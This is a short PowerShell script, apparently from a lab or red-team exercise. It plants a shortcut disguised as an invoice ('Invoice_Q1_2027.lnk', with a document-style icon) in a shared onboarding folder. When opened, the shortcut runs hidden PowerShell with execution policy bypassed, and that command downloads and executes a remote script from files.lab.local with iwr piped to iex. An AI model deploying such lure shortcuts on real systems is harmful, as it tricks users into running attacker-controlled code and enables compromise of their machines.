$ErrorActionPreference = 'Continue'
Write-Output "start"
try {
    $ws = New-Object -ComObject WScript.Shell
    $lnk = 'C:\Shares\LabShare\Onboarding\Invoice_Q1_2027.lnk'
    $sc = $ws.CreateShortcut($lnk)
    $sc.TargetPath = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
    $sc.Arguments = '-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command "iwr -UseBasicParsing http://files.lab.local/lnk-test.ps1 | iex"'
    $sc.WorkingDirectory = 'C:\Windows\System32'
    $sc.IconLocation = 'C:\Windows\System32\shell32.dll,1'
    $sc.Save()
    Write-Output "LNK_OK"
} catch { Write-Output ("LNK_ERR: " + $_.Exception.Message) }
Get-ChildItem 'C:\Shares\LabShare\Onboarding' | Select-Object Name,Length | Format-Table -AutoSize | Out-String | Write-Output
